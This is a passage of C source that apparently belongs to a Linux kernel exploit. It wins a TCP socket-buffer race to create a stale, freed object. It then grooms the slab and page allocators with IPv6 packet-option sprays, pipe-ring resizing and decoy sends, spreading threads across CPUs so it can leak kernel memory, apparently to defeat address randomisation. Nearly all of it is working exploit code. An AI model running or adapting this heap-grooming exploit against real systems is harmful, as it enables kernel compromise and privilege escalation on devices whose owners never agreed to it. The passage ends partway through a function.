	struct full_post2k_arg args[FULL_POST2K_WORKERS];
	int created[FULL_POST2K_WORKERS];
	unsigned int i, total = 0;

	if (wanted == 0)
		return 0;
	memset(args, 0, sizeof(args));
	for (i = 0; i < FULL_POST2K_WORKERS; i++) {
		args[i].count = (unsigned int)(wanted / FULL_POST2K_WORKERS +
			(i < wanted % FULL_POST2K_WORKERS ? 1U : 0U));
		created[i] = pthread_create(&tids[i], NULL,
					    full_post2k_worker, &args[i]) == 0;
		if (!created[i])
			full_post2k_worker(&args[i]);
	}
	for (i = 0; i < FULL_POST2K_WORKERS; i++) {
		if (created[i])
			(void)pthread_join(tids[i], NULL);
		total += args[i].ok;
	}
	fprintf(stderr, "LEAKPOST2K total=%u want=%lu\n", total, wanted);
	return total;
}

/* Pipe-ring kmalloc-cg-2k drain: pipe_resize_ring() allocates the
 * 1280 B ring array with GFP_KERNEL_ACCOUNT, while IPV6_2292PKTOPTIONS
 * uses the unaccounted kmalloc-2k cache.  In the app domain the two
 * caches are distinct; pre-resizing extra 128 KiB pipes fills the same
 * cache the leak rings will use. */
static unsigned int full_pipe_drain_prepare(void)
{
	unsigned long wanted = 1024UL;
	const char *e = getenv("LEAK_PIPE_DRAIN");
	unsigned int made = 0;
	unsigned long i;
	int last_errno = 0;

	if (e != NULL && e[0] != '\0')
		wanted = strtoul(e, NULL, 0);
	if (wanted == 0)
		return 0;
	for (i = 0; i < wanted && !stopping(); i++) {
		int p[2];
		int size;

		if (pipe2(p, O_CLOEXEC) != 0) {
			last_errno = errno;
			break;
		}
		size = fcntl(p[1], F_SETPIPE_SZ, FULL_LEAK_PIPE_SIZE);
		if (size != (int)FULL_LEAK_PIPE_SIZE) {
			last_errno = errno;
			(void)close(p[0]);
			(void)close(p[1]);
			break;
		}
		/* Intentionally leak both fds: they hold the cg-2k objects
		 * populated by this drain (closing would repopulate the
		 * cache with free objects for later attempts). */
		made++;
	}
	fprintf(stderr, "LEAKPIPE_DRAIN made=%u want=%lu errno=%d\n",
		made, wanted, last_errno);
	return made;
}

/* Honor app domain cannot pin threads, so the order-3 frag page freed by
 * consume_exact() lands on whichever CPU ran that recv, while the first
 * pipe-ring kmalloc-2k slab that can reclaim it must be allocated on the
 * same CPU.  Spread both the kmalloc-2k drain and the pipe resize over all
 * six app-visible CPUs.  Main still resizes the first few pipes itself
 * immediately after consume_exact() (fast path when it did not migrate);
 * the worker on each CPU covers the case where it did. */
#define FULL_SPREAD_CPUS 6U
#define FULL_SPREAD_WORKERS 18U

struct full_spread_reclaim {
	struct full_2k_drain *drain;
	int (*pipes)[2];
	unsigned int made;
	unsigned int drain_total;
	unsigned int workers_started;
	int aux_rx;
	int target_cpu;
	int worker_consume;
	unsigned char opt[FULL_LEAK_DRAIN_2K_OPTLEN];
	atomic_uint next_drain;
	atomic_uint total_drained;
	atomic_uint drain_done;
	atomic_int abort;
	atomic_int consume_go;
	atomic_int fast_claimed;
	atomic_int fast_done;
	atomic_int fast_err;
	atomic_int resize_go;
	atomic_uint next_pipe;
	atomic_uint resized;
	atomic_uint resize_cpu[8];
	int fast_cpu;
	int fast_end;
	int consume_cpu_before;
	int consume_cpu_after;
	unsigned int fast_ok;
	unsigned int fast_migrated;
	pthread_t tids[FULL_SPREAD_WORKERS];
	int created[FULL_SPREAD_WORKERS];
};

static void *full_spread_worker(void *opaque)
{
	struct full_spread_reclaim *c = opaque;

	/* Drain kmalloc-2k from every CPU by having all workers pull from
	 * one dynamic work queue: 18 runnable workers spread over the six
	 * app-visible CPUs, and every CPU keeps allocating until the queue
	 * is empty, leaving at most its active slab partially free. */
	for (;;) {
		unsigned int slot;
		int fd;

		if (atomic_load_explicit(&c->abort, memory_order_acquire))
			break;
		slot = atomic_fetch_add_explicit(&c->next_drain, 1U,
						 memory_order_relaxed);
		if (slot >= c->drain_total)
			break;
		fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		if (fd < 0 ||
		    setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTOPTIONS,
			       c->opt, sizeof(c->opt)) != 0) {
			if (fd >= 0)
				(void)close(fd);
			atomic_store_explicit(&c->abort, 1,
					      memory_order_release);
			break;
		}
		c->drain->fds[slot] = fd;
		atomic_fetch_add_explicit(&c->total_drained, 1U,
					  memory_order_release);
	}
	atomic_fetch_add_explicit(&c->drain_done, 1U, memory_order_release);
	if (!c->worker_consume)
		while (atomic_load_explicit(&c->abort, memory_order_acquire) == 0 &&
		       atomic_load_explicit(&c->resize_go, memory_order_acquire) == 0) {
			if (stopping())
				break;
			(void)distinct_futex_wait(&c->resize_go, 0);
		}
	else
	while (atomic_load_explicit(&c->abort, memory_order_acquire) == 0 &&
	       atomic_load_explicit(&c->consume_go, memory_order_acquire) == 0) {
		if (stopping())
			break;
		(void)distinct_futex_wait(&c->consume_go, 0);
	}
	/* Honor app domain cannot pin: consume_exact() must run on the CPU
	 * where the L skb was allocated (target_cpu).  tcp_eat_recv_skb()
	 * calls skb_attempt_defer_free(), which defers freeing the skb to
	 * skb->alloc_cpu when it differs from the current CPU; only a
	 * consume on target_cpu drops the last order-3 page reference
	 * synchronously into target_cpu's PCP.  The winner then immediately
	 * allocates the first 48 pipe rings on that CPU: at most 15
	 * kmalloc-2k objects can remain in an active slab, so at least two
	 * new order-3 slabs are allocated from the PCP head (the page just
	 * freed by consume_exact()). */
	if (c->worker_consume &&
	    atomic_load_explicit(&c->abort, memory_order_acquire) == 0 &&
	    atomic_load_explicit(&c->consume_go, memory_order_acquire) != 0) {
		uint64_t claim_end = monotonic_ns() + UINT64_C(3000000000);
		int mine = 0;

		while (atomic_load_explicit(&c->abort, memory_order_acquire) == 0 &&
		       atomic_load_explicit(&c->fast_claimed,
					    memory_order_acquire) == 0 &&
		       !stopping() && monotonic_ns() < claim_end) {
			if (sched_getcpu() == c->target_cpu) {
				int expected = 0;

				if (atomic_compare_exchange_strong(
					    &c->fast_claimed, &expected, 1)) {
					mine = 1;
					break;
				}
			}
			cpu_relax_local();
		}
		if (mine) {
			unsigned int fast = c->made < 48U ? c->made : 48U;
			unsigned int ri, ok = 0, migrated = 0;
			int fast_cpu = sched_getcpu();
			int err;

			c->fast_cpu = fast_cpu;
			c->consume_cpu_before = fast_cpu;
			err = consume_exact(c->aux_rx, FULL_LEAK_LOST_SIZE);
			c->consume_cpu_after = sched_getcpu();
			atomic_store_explicit(&c->fast_err, err,
					      memory_order_release);
			for (ri = 0; ri < fast; ri++) {
				int size, cpu;

				do {
					size = fcntl(c->pipes[ri][1],
						     F_SETPIPE_SZ,
						     FULL_LEAK_PIPE_SIZE);
				} while (size < 0 && errno == EINTR);
				if (size != (int)FULL_LEAK_PIPE_SIZE)
					break;
				ok++;
				cpu = sched_getcpu();
				if (cpu >= 0 && cpu < 8)
					atomic_fetch_add_explicit(
						&c->resize_cpu[cpu], 1U,
						memory_order_relaxed);
				if (cpu != fast_cpu)
					migrated++;
			}
			c->fast_end = sched_getcpu();
			c->fast_ok = ok;
			c->fast_migrated = migrated;
			atomic_store_explicit(&c->next_pipe, fast,
					      memory_order_relaxed);
			atomic_store_explicit(&c->resized, ok,
					      memory_order_relaxed);
			atomic_store_explicit(&c->fast_done, 1,
					      memory_order_release);
			atomic_store_explicit(&c->resize_go, 1,
					      memory_order_release);
			distinct_futex_wake(&c->resize_go);
		} else {
			while (atomic_load_explicit(&c->abort,
						    memory_order_acquire) == 0 &&
			       atomic_load_explicit(&c->resize_go,
						    memory_order_acquire) == 0) {
				if (stopping())
					break;
				(void)distinct_futex_wait(&c->resize_go, 0);
			}
		}
	}
	if (atomic_load_explicit(&c->abort, memory_order_acquire) == 0) {
		for (;;) {
			unsigned int idx = atomic_fetch_add_explicit(
				&c->next_pipe, 1U, memory_order_relaxed);
			int size;

			if (idx >= c->made)
				break;
			do {
				size = fcntl(c->pipes[idx][1],
					     F_SETPIPE_SZ,
					     FULL_LEAK_PIPE_SIZE);
			} while (size < 0 && errno == EINTR);
			if (size == (int)FULL_LEAK_PIPE_SIZE) {
				int cpu = sched_getcpu();

				atomic_fetch_add_explicit(&c->resized, 1U,
							  memory_order_relaxed);
				if (cpu >= 0 && cpu < 8)
					atomic_fetch_add_explicit(
						&c->resize_cpu[cpu], 1U,
						memory_order_relaxed);
			}
		}
	}
	return NULL;
}

static void full_spread_join(struct full_spread_reclaim *c)
{
	unsigned int i;

	for (i = 0; i < FULL_SPREAD_WORKERS; i++) {
		if (c->created[i]) {
			(void)pthread_join(c->tids[i], NULL);
			c->created[i] = 0;
		}
	}
}

static int full_spread_start(struct full_spread_reclaim *c,
			     struct full_2k_drain *drain, unsigned long wanted,
			     int (*pipes)[2], unsigned int made,
			     int target_cpu, int aux_rx, int worker_consume)
{
	unsigned int i;
	unsigned long total;

	memset(c, 0, sizeof(*c));
	c->drain = drain;
	c->pipes = pipes;
	c->made = made;
	c->target_cpu = target_cpu;
	c->aux_rx = aux_rx;
	c->worker_consume = worker_consume;
	if (wanted < FULL_SPREAD_WORKERS)
		wanted = FULL_SPREAD_WORKERS;
	if (wanted > 65536UL)
		wanted = 65536UL;
	total = wanted;
	c->drain_total = (unsigned int)total;
	atomic_init(&c->next_drain, 0);
	atomic_init(&c->total_drained, 0);
	atomic_init(&c->drain_done, 0);
	atomic_init(&c->abort, 0);
	atomic_init(&c->consume_go, 0);
	atomic_init(&c->fast_claimed, 0);
	atomic_init(&c->fast_done, 0);
	atomic_init(&c->fast_err, 0);
	atomic_init(&c->resize_go, 0);
	atomic_init(&c->next_pipe, 0);
	atomic_init(&c->resized, 0);
	for (i = 0; i < 8; i++)
		atomic_init(&c->resize_cpu[i], 0);
	full_build_2k_drain_opt(c->opt);
	drain->fds = malloc(total * sizeof(int));
	if (drain->fds == NULL)
		return ENOMEM;
	for (i = 0; i < total; i++)
		drain->fds[i] = -1;
	drain->count = 0;
	for (i = 0; i < FULL_SPREAD_WORKERS; i++) {
		c->created[i] = pthread_create(&c->tids[i], NULL,
					       full_spread_worker, c) == 0;
		if (!c->created[i])
			fprintf(stderr, "LEAKSPREAD thread_fail i=%u\n", i);
	}
	{
		unsigned int n = 0;

		for (i = 0; i < FULL_SPREAD_WORKERS; i++)
			n += c->created[i] ? 1U : 0U;
		c->workers_started = n;
		if (n < FULL_SPREAD_CPUS) {
			atomic_store_explicit(&c->abort, 1, memory_order_release);
			distinct_futex_wake(&c->consume_go);
			distinct_futex_wake(&c->resize_go);
			full_spread_join(c);
			free(drain->fds);
			drain->fds = NULL;
			return EAGAIN;
		}
	}
	return 0;
}

static bool full_run_leak_stage(struct full_leak_stage *stage,
				unsigned int stage_index,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu,
				int q_cpu,
				uint64_t *validated_slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct full_2k_drain drain;
	struct full_spread_reclaim spread;
	bool use_spread;
	bool early_reclaim;
	int early_cpu_before = -1;
	int early_cpu_after = -1;
	uint64_t candidate = 0;
	unsigned int aux_ooo = 0;
	unsigned int fd_budget;
	unsigned int unacked = UINT_MAX;
	unsigned int i;
	int queued = 0;
	int error_number;
	int thread_error;

	full_init_leak_stage(stage);
	memset(&drain, 0, sizeof(drain));
	memset(&spread, 0, sizeof(spread));
	use_spread = !affinity_effective() &&
		     getenv("UAR_SEQ_RECLAIM") == NULL;
	early_reclaim = !affinity_effective() &&
			getenv("UAR_OLD_RECLAIM_ORDER") == NULL;
	stage->aux_argument.cpu = q_cpu;
	stage->aux_argument.b_cpu = q_cpu;
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	{
		const char *le = getenv("LEAK_ATTEMPTS");
		const char *ge = getenv("GATE_ATTEMPTS");
		const char *ae = le ? le : ge;
		unsigned long gv;

		if (ae && (gv = strtoul(ae, NULL, 0)) >= 1 &&
		    gv <= DISTINCT_MAX_ATTEMPTS)
			config.attempts = (unsigned int)gv;
	}
	config.delay_us = full_leak_delay_us[stage_index];
	config.port_offset = full_stage_port_offset(false, stage_index);

	error_number = make_aux_pair(filter, &stage->aux);
	if (error_number != 0)
		distinct_quarantine("leak aux pair allocation failed", false);
	stage->aux_tx_idle_wmem = socket_wmem_alloc(stage->aux.tx);
	fprintf(stderr, "LEAKAUX_WMEM idle=%u\n",
		stage->aux_tx_idle_wmem);
	/* aux.rx ends up with the freed B skb linked in its receive queue
	 * after the leak; park duplicates in the keeper before any purge so
	 * a fatal signal can never close the last reference. */
	keeper_hold_fd(stage->aux.tx);
	keeper_hold_fd(stage->aux.rx);
	thread_error = pthread_create(&stage->aux_thread, NULL,
				      full_leak_aux_thread,
				      &stage->aux_argument);
	if (thread_error != 0)
		distinct_quarantine("leak aux thread allocation failed", false);
	stage->aux_started = true;
	if (!distinct_wait_nonzero(&stage->aux_argument.ready,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L preparation failed", false);
	if (ioctl(stage->aux.rx, FIONREAD, &queued) != 0 || queued != 0)
		distinct_quarantine("leak aux L filter state ambiguous", false);
	if (!affinity_effective()) {
		/* Unpinned: aux L and B must be sent by the same task (the
		 * Q-target worker) so both share one task_frag order-3 page.
		 * Retire the aux thread now; it holds no aux data. */
		atomic_store_explicit(&stage->aux_argument.phase, -1,
				      memory_order_release);
		distinct_futex_wake(&stage->aux_argument.phase);
	}
	if (decoy_enabled()) {
		int hcpu = decoy_pick_cpu(old_cpu, morph_cpu, v_cpu, q_cpu);
		unsigned int dc;

		error_number = pin_current_thread(hcpu);
		if (error_number != 0)
			distinct_quarantine("decoy prepare CPU migration failed",
					    false);
		if (g_stage_a_decoy_cached) {
			stage->decoys = g_stage_a_decoy_cache;
			memset(&g_stage_a_decoy_cache, 0,
			       sizeof(g_stage_a_decoy_cache));
			g_stage_a_decoy_cached = false;
			dc = stage->decoys.count;
			fprintf(stderr,
				"DECOY_PREPARE stage=A pairs=%u cpu=%d reused=1\n",
				dc, hcpu);
		} else {
			dc = decoy_prepare(&stage->decoys, filter);
			fprintf(stderr,
				"DECOY_PREPARE stage=A pairs=%u cpu=%d\n",
				dc, hcpu);
		}
		time_mark("A_decoy_prepared");
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine("leak reclaim CPU migration failed",
					    false);
		if (dc == 0) {
			full_cleanup_safe_leak_gate_miss(stage);
			return false;
		}
	} else {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine("leak reclaim CPU migration failed",
					    false);
	}
	/* Make q_cpu's active skbuff_fclone_cache slab a sparsely populated
	 * fresh slab (slabinfo readable in shell/root domain).  The race's
	 * Q-lane allocations and the later L send cannot exhaust it, so
	 * closing q_fd returns the stale object to the per-CPU freelist even
	 * if a background fclone allocation happened in between. */
	if (full_prime_fclone_slab(q_cpu) < 0)
		fprintf(stderr, "PRIME_SLAB unavailable cpu=%d\n", q_cpu);
	time_mark("A_prime_slab");

	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		if (decoy_enabled() && stage->decoys.pairs != NULL &&
		    stage->decoys.count != 0 && !stage->decoys.sent &&
		    !g_stage_a_decoy_cached) {
			g_stage_a_decoy_cache = stage->decoys;
			memset(&stage->decoys, 0, sizeof(stage->decoys));
			g_stage_a_decoy_cached = true;
			fprintf(stderr, "DECOY_STASH stage=A pairs=%u\n",
				g_stage_a_decoy_cache.count);
		} else {
			decoy_discard(&stage->decoys);
		}
		full_cleanup_safe_leak_gate_miss(stage);
		if (stopping())
			distinct_quarantine("deadline during leak gate", false);
		return false;
	}
	/* Stage A never closes old_fd; keep it alive in the keeper too. */
	keeper_hold_fd(stage->race.old_fd);
	if (!stage->race.hazardous)
		distinct_quarantine("leak gate returned without hazardous root",
				    false);
	stage->gate = true;
	lab_leak_hazardous = 1;
	fprintf(stderr, "LEAKMARK root\n");
	time_mark("A_race_root");
	{
		int q_target = q_cpu;

		if (!affinity_effective()) {
			q_target = stage->race.q_lane_cpu;
			if (q_target < 0 || q_target > 7)
				q_target = q_cpu;
		}
		/* Pin the logical target used by the decoy arm exclusion and
		 * the Q close+B worker to the CPU where the Q lane actually
		 * allocated the stale fclone object. */
		stage->race.q_lane_cpu = q_target;
	}
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	if (stage->decoys.count != 0)
		stage->aux_argument.decoys = &stage->decoys;
	if (!affinity_effective()) {
		int q_actual = stage->race.q_lane_cpu;

		if (q_actual < 0 || q_actual > 7)
			q_actual = q_cpu;
		/* Let one worker on q_actual send aux L, close q_fd and
		 * send aux B in the same task, so L and B share one
		 * task_frag order-3 page (B at page offset 80 ->
		 * pipe_buffer[2]).  Arm decoys only after the close/B
		 * cycle so the arm-L spray cannot disturb the target CPU
		 * active slab before B reclaims the stale slot. */
		stage->aux_argument.close_fd = stage->race.q_fd;
		fprintf(stderr,
			"Q_CLOSE_B_SPREAD_START q_lane_cpu=%d target=%d do_l=1\n",
			q_actual, q_actual);
		atomic_store_explicit(&stage->aux_argument.delegate_b, 1,
				      memory_order_release);
		full_run_q_close_b_workers(stage, q_actual, 1);
		if (atomic_load_explicit(&stage->aux_argument.q_worker_done,
					 memory_order_acquire) == 0 ||
		    atomic_load_explicit(&stage->aux_argument.b_done,
					 memory_order_acquire) == 0 ||
		    atomic_load_explicit(&stage->aux_argument.l_done,
					 memory_order_acquire) == 0 ||
		    atomic_load_explicit(&stage->aux_argument.error,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&stage->aux_argument.q_closed,
					 memory_order_acquire) == 0) {
			if (atomic_load_explicit(&stage->aux_argument.q_closed,
						 memory_order_acquire) == 0)
				distinct_quarantine("leak Q close failed", false);
			distinct_quarantine("leak B reclaim failed", false);
		}
		if (stage->decoys.count != 0) {
			unsigned int ds = decoy_arm_l(&stage->decoys, q_actual);

			fprintf(stderr, "DECOY_ARM_L stage=A sent=%u\n", ds);
		}
		stage->race.q_fd = -1;
		fprintf(stderr, "LEAKMARK l_sent\n");
		fprintf(stderr, "LEAKMARK q_closed\n");
		fprintf(stderr, "LEAKMARK b_done\n");
	} else {
		/* Send L while q_fd still owns the stale fclone skb, so L
		 * cannot steal that slot; both L and B stay within the initial
		 * cwnd. */
		atomic_store_explicit(&stage->aux_argument.phase, 1,
				      memory_order_release);
		distinct_futex_wake(&stage->aux_argument.phase);
		{
			uint64_t l_end = deadline_after_ms(BARRIER_TIMEOUT_MS);
			while (atomic_load_explicit(&stage->aux_argument.l_done,
						    memory_order_acquire) == 0) {
				if (stopping() || monotonic_ns() >= l_end)
					break;
				sched_yield();
			}
		}
		if (atomic_load_explicit(&stage->aux_argument.l_done,
					 memory_order_acquire) == 0 ||
		    atomic_load_explicit(&stage->aux_argument.error,
					 memory_order_acquire) != 0)
			distinct_quarantine("leak aux L reclaim failed", false);
		fprintf(stderr, "LEAKMARK l_sent\n");
		if (stage->decoys.count != 0) {
			unsigned int ds = decoy_arm_l(&stage->decoys,
						      stage->race.q_lane_cpu);

			fprintf(stderr, "DECOY_ARM_L stage=A sent=%u\n", ds);
		}
		stage->aux_argument.close_fd = stage->race.q_fd;
		atomic_store_explicit(&stage->aux_argument.phase, 2,
				      memory_order_release);
		distinct_futex_wake(&stage->aux_argument.phase);
		{
			uint64_t b_end = deadline_after_ms(BARRIER_TIMEOUT_MS);
			while (atomic_load_explicit(&stage->aux_argument.b_done,
						    memory_order_acquire) == 0) {
				if (stopping() || monotonic_ns() >= b_end)
					break;
				sched_yield();
			}
		}
		if (atomic_load_explicit(&stage->aux_argument.b_done,
					 memory_order_acquire) == 0 ||
		    atomic_load_explicit(&stage->aux_argument.error,
					 memory_order_acquire) != 0) {
			if (atomic_load_explicit(&stage->aux_argument.q_closed,
						 memory_order_acquire) == 0)
				distinct_quarantine("leak Q close failed", false);
			distinct_quarantine("leak B reclaim failed", false);
		}
		stage->race.q_fd = -1;
		fprintf(stderr, "LEAKMARK q_closed\n");
		fprintf(stderr, "LEAKMARK b_done\n");
	}
	if (stage->decoys.count != 0) {
		unsigned int ds;
		int decoy_bad;

		/* Fire decoy B segments only after the aux thread's primary
		 * B send: every B send allocates one live fclone object and
		 * parks its receive clone as a valid single-node OOO root,
		 * covering the stale slot if the primary B missed it. */
		ds = decoy_fire_b(&stage->decoys, q_cpu);
		fprintf(stderr,
			"DECOY_FIRE stage=A pairs=%u sent=%u ooo=%u err_pairs=%u incomplete=%d incomplete_n=%u\n",
			stage->decoys.count, ds, stage->decoys.ooo,
			stage->decoys.err_pairs,
			stage->decoys.incomplete ? 1 : 0,
			stage->decoys.incomplete_count);
		time_mark("A_decoy_fired");
		decoy_bad = stage->decoys.incomplete;
		stage->aux_argument.decoys = NULL;
		if (decoy_bad) {
			fprintf(stderr,
				"DECOY_INCOMPLETE stage=%u incomplete=%u; abandoning leak victim without purge\n",
				stage_index, stage->decoys.incomplete_count);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			full_join_q_close_b_workers(stage);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak decoy-incomplete aux join failed",
					false);
			stage->aux_joined = true;
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
	}
	{
		unsigned int aooo = 0, armem = 0, ablk = 0;
		int q1 = 0;
		(void)ioctl(stage->aux.rx, FIONREAD, &q1);
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		(void)read_socket_meminfo(stage->aux.rx, &armem, &ablk);
		fprintf(stderr, "LEAKAUX before_purge ooo=%u rmem=%u bl=%u fionread=%d\n",
			aooo, armem, ablk, q1);
	}
	{
		int vr = diag_prepurge(stage->race.victim_fd, 2, stage_index,
				       stage->race.attempt);

		if (vr == 0) {
			fprintf(stderr,
				"LEAK_VERIFY_MISS stage=%u attempt=%u; abandoning victim without purge\n",
				stage_index, stage->race.attempt);
			atomic_store_explicit(&stage->aux_argument.release, 1,
					      memory_order_release);
			distinct_futex_wake(&stage->aux_argument.release);
			full_join_q_close_b_workers(stage);
			thread_error = pthread_join(stage->aux_thread, NULL);
			if (thread_error != 0)
				distinct_quarantine(
					"leak verify-miss aux join failed",
					false);
			stage->aux_joined = true;
			/* Leak victim_fd and aux sockets: closing a victim with
			 * a dangling out-of-order tree would purge and panic. */
			stage->race.victim_fd = -1;
			decoy_park(&stage->decoys);
			return false;
		}
		if (vr < 0) {
			decoy_park(&stage->decoys);
			pause_retain("verify_error");
		}
		if (vr == 2) {
			fprintf(stderr,
				"LEAK_VERIFY_REQUIRED stage=%u attempt=%u; refusing unverified purge\n",
				stage_index, stage->race.attempt);
			decoy_park(&stage->decoys);
			pause_retain("verify_required");
		}
	}
	/* Create the leak pipes before the victim purge.  pipe2() allocates
	 * inode/file/pipe objects and takes measurable time; doing it after
	 * the purge widens the window in which the purged stale B skb's freed
	 * fclone slot can be overwritten by unrelated allocations.  None of
	 * these allocations come from skbuff_fclone_cache, and this point is
	 * after Q close/B, decoy arm/fire and the pre-purge verification, so
	 * the purge ordering itself is unchanged. */
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT) {
		unsigned int pi;

		for (pi = 0; pi < stage->pipes_made; pi++) {
			if (stage->pipes[pi][0] >= 0)
				(void)close(stage->pipes[pi][0]);
			if (stage->pipes[pi][1] >= 0)
				(void)close(stage->pipes[pi][1]);
			stage->pipes[pi][0] = -1;
			stage->pipes[pi][1] = -1;
		}
		free(stage->pipes);
		stage->pipes = NULL;
		stage->pipes_made = 0;
		distinct_quarantine("default pipe precreation failed", false);
	}
	fprintf(stderr, "LEAKMARK pipes_created\n");
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	fprintf(stderr, "LEAKMARK victim_purge\n");
	time_mark("A_purged");
	{
		unsigned int aooo = 0, armem = 0, ablk = 0;
		(void)read_ooo_packets(stage->aux.rx, &aooo);
		(void)read_socket_meminfo(stage->aux.rx, &armem, &ablk);
		fprintf(stderr, "LEAKAUX after_purge ooo=%u rmem=%u bl=%u\n",
			aooo, armem, ablk);
	}

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	full_join_q_close_b_workers(stage);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;
	fprintf(stderr, "LEAKMARK aux_joined\n");
	time_mark("A_aux_joined");
	/* The drop-L filter is only needed to keep L out of aux.rx until the
	 * stale-OOO purge above has run.  Detach it before polling for the
	 * retransmit so L's first RTO (~200 ms after the send) is accepted as
	 * soon as it fires; detaching after the purge delay would drop that
	 * RTO and force the second one (~600 ms).  aux_ooo is diagnostic. */
	(void)read_ooo_packets(stage->aux.rx, &aux_ooo);
	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	full_wait_task_exit("q_worker", stage->q_worker_tid);
	full_wait_task_exit("aux", stage->aux_argument.tid);
	time_mark("A_aux_settled");
	/* Poll for L's retransmit immediately; do not sleep unconditionally.
	 * UAR_SETTLE_US is only an opt-in minimum elapsed time since the
	 * sender tasks exited (default 0).  The old 50/300 ms fixed settle
	 * left the purged stale B skb exposed to unrelated fclone reuse
	 * before the scan and is no longer used by default. */
	{
		const char *se = getenv("UAR_SETTLE_US");
		unsigned long settle_us = 0;
		uint64_t settle_deadline;
		uint64_t wait_start;
		uint64_t wait_us;
		uint64_t settle_extra_us = 0;
		int required = (int)(FULL_LEAK_LOST_SIZE +
				     FULL_LEAK_AUX_B_SIZE);

		if (se != NULL && se[0] != '\0')
			settle_us = strtoul(se, NULL, 0);
		settle_deadline = monotonic_ns() +
			(uint64_t)settle_us * UINT64_C(1000);
		fprintf(stderr,
			"LEAKWAIT_L start required=%d settle_us=%lu\n",
			required, settle_us);
		wait_start = monotonic_ns();
		error_number = wait_for_queued_bytes(
			stage->aux.rx, required,
			deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
		wait_us = (monotonic_ns() - wait_start) / UINT64_C(1000);
		if (error_number != 0) {
			fprintf(stderr,
				"LEAKWAIT_L fail queued=%d wait_us=%llu errno=%d\n",
				queued, (unsigned long long)wait_us,
				error_number);
			distinct_quarantine("leak retransmit failed", false);
		}
		if (settle_us != 0 && monotonic_ns() < settle_deadline) {
			uint64_t extra_start = monotonic_ns();

			while (!stopping() &&
			       monotonic_ns() < settle_deadline)
				usleep(200);
			settle_extra_us =
				(monotonic_ns() - extra_start) / UINT64_C(1000);
		}
		fprintf(stderr,
			"LEAKWAIT_L ready queued=%d wait_us=%llu extra_us=%llu\n",
			queued, (unsigned long long)wait_us,
			(unsigned long long)settle_extra_us);
	}
	fprintf(stderr, "LEAKQUEUED queued=%d\n", queued);
	time_mark("A_l_retrans");
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	/* Wait for the cumulative ACK first so the TX originals drop their
	 * frag-page references while the clone still sits in aux.rx's receive
	 * queue.  Then pack kmalloc-2k immediately before consume_exact()
	 * frees that last clone reference on q_cpu, so the order-3 page lands
	 * on q_cpu's PCP list and the following pipe-ring slab allocations
	 * reuse it without any intervening ACK wait. */
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);
	time_mark("A_acked_wait");
	/* tcp_get_info reports packets_out before tcp_clean_rtx_queue unlinks
	 * and frees the original skb.  Wait for TX write memory to return to
	 * its idle value and take the socket lock via TCP_NODELAY so B's TX
	 * skb (and its page reference) is really released before we consume
	 * L on the target CPU. */
	{
		uint32_t idle = stage->aux_tx_idle_wmem;
		uint32_t wmem = UINT32_MAX;
		uint64_t wdl = deadline_after_ms(2000);
		int released = 0;

		while (!stopping()) {
			wmem = socket_wmem_alloc(stage->aux.tx);
			if (wmem == UINT32_MAX)
				break;
			if (idle != UINT32_MAX && wmem <= idle) {
				released = 1;
				break;
			}
			if (monotonic_ns() >= wdl)
				break;
			usleep(200);
		}
		fprintf(stderr,
			"LEAKACK_BARRIER wmem=%u idle=%u released=%d\n",
			wmem, idle, released);
		{
			int one = 1;

			if (setsockopt(stage->aux.tx, IPPROTO_TCP,
				       TCP_NODELAY, &one, sizeof(one)) != 0)
				fprintf(stderr,
					"LEAKACK_BARRIER nodelay_errno=%d\n",
					errno);
		}
	}
	if (!use_spread) {
		error_number = full_2k_drain_prepare(&drain);
		if (error_number != 0) {
			full_2k_drain_destroy(&drain);
			distinct_quarantine("leak 2k drain allocation failed", false);
		}
	} else {
		unsigned long wanted = FULL_LEAK_DRAIN_2K_DEFAULT;
